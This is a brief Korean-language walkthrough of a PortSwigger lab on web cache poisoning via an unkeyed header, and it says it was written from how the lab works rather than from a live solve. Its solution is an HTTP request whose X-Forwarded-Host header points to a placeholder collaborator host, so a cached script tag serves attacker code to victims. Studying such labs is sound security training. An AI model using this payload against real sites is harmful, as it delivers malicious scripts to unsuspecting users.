# 캐시 키에 없는 헤더를 이용한 웹 캐시 포이즈닝

- 원문: [Lab](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-an-unkeyed-header)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

캐시 키에 없는 헤더로 스크립트 출처를 오염.

## 풀이

```
GET /?cb=1 HTTP/1.1
X-Forwarded-Host: COLLABORATOR
```

응답에 `<script src="//COLLABORATOR/...">`로 반영되면 캐시에 저장 → 피해자에게 배달.

## 포인트

- unkeyed 헤더가 응답에 반영되는지가 핵심.
